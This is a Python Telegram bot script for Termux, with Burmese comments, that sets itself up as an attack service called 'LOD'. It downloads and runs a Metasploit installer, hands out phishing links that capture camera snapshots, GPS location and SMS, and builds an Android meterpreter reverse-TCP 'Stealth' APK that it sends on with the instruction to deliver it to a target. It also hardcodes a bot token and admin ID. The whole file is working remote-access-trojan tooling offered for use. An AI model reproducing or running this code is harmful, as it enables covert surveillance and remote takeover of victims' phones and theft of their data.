# -*- coding: utf-8 -*-
import os
import subprocess
import sys
import time
import threading

# --- [ အဆင့် ၁ - လိုအပ်တာတွေ အကုန်အော်တိုသွင်းမည့်အပိုင်း ] ---
def setup_environment():
    print("🔱 [LOD SYSTEM] အကုန်အစအဆုံး Setup လုပ်နေပါပြီ။ ခဏစောင့်ပါ...")
    
    # Package များ အော်တိုသွင်းခြင်း
    commands = [
        "pkg update -y",
        "pkg upgrade -y",
        "pkg install python nodejs wget curl git openssh -y",
        "pkg install apksigner -y",
        "pip install pyTelegramBotAPI requests flask"
    ]
    
    for cmd in commands:
        print(f"📦 Installing: {cmd}")
        subprocess.run(cmd, shell=True)

    # Metasploit (msfvenom) ရှိမရှိစစ်ပြီး မရှိရင် အော်တိုသွင်းခြင်း
    msf_path = "/data/data/com.termux/files/usr/bin/msfvenom"
    if not os.path.exists(msf_path):
        print("☣️ [LOD SYSTEM] Metasploit မရှိသေးပါ။ အော်တိုသွင်းနေပါသည် (၁၅ မိနစ်ခန့် ကြာနိုင်သည်)...")
        msf_install = "wget https://raw.githubusercontent.com/gushmazuko/metasploit_in_termux/master/metasploit.sh && chmod +x metasploit.sh && ./metasploit.sh"
        subprocess.run(msf_install, shell=True)
    else:
        print("✅ [LOD SYSTEM] Metasploit အဆင်သင့်ရှိပါသည်။")

# Setup ကို အရင်လုပ်မယ်
setup_environment()

# --- [ အဆင့် ၂ - SETUP ပြီးမှ Library များကို Import လုပ်မည် ] ---
import telebot
import requests
from telebot import types

# --- [ CONFIG - ကိုကြီးရဲ့ Token ] ---
TOKEN = "8766340099:AAHtotYPQg84aOIN4iT0Pqr4nkbkvfPGeXo"
ADMIN_ID = 1930138915
bot = telebot.TeleBot(TOKEN)
BASE_URL = "https://lod-v32-secure.pages.dev"

def get_ip():
    try: return requests.get('https://api.ipify.org', timeout=5).text
    except: return "127.0.0.1"

# --- [ အဆင့် ၃ - BOT LOGIC ] ---
@bot.message_handler(commands=['start'])
def start_handler(message):
    bot.send_message(message.chat.id, "🔱 **LOD MASTER SYSTEM V34 ONLINE**\n\nSetup အားလုံး ပြီးမြောက်ပါပြီ။\nယခု သင်၏ Token ကို ပေးပို့၍ Payload ထုတ်ယူပါ။")

@bot.message_handler(func=lambda m: ":" in m.text)
def generate_all(message):
    uid = message.chat.id
    ip = get_ip()
    bot.send_message(uid, "⏳ **LOD Factory: Generating Payload & APK...**")

    output = (
        f"🚀 **LOD V34 READY**\n🌐 IP: `{ip}`\n------------------\n"
        f"📸 SNAP: `{BASE_URL}/snap.html?id={uid}`\n"
        f"📍 GPS: `{BASE_URL}/gps.html?id={uid}`\n"
        f"📩 SMS: `{BASE_URL}/sms.html?id={uid}`\n"
        f"------------------\n☣️ **RAT BUILDER:** APK Build စတင်နေပါပြီ..."
    )
    bot.send_message(uid, output, parse_mode="Markdown")

    # APK Build Thread
    threading.Thread(target=build_and_send, args=(uid, ip)).start()

def build_and_send(uid, ip):
    apk_name = f"LOD_Stealth_{uid}.apk"
    cmd = f"msfvenom -p android/meterpreter/reverse_tcp LHOST={ip} LPORT=4444 -o {apk_name}"
    
    try:
        bot.send_message(uid, "⚙️ **Building Stealth APK... (1-2 mins)**")
        subprocess.run(cmd, shell=True, check=True)
        if os.path.exists(apk_name):
            with open(apk_name, 'rb') as f:
                bot.send_document(uid, f, caption=f"✅ **LOD_Stealth V1 READY!**\nTarget ထံသို့ ပို့လိုက်ပါ ကိုကြီး။")
            os.remove(apk_name)
    except:
        bot.send_message(uid, "❌ **Build Error:** Metasploit Run ရာတွင် အဆင်မပြေဖြစ်နေပါသည်။")

# --- [ အဆင့် ၄ - RUN BOT ] ---
print("\n[+] LOD SYSTEM IS ONLINE & WAITING...")
bot.polling(none_stop=True)
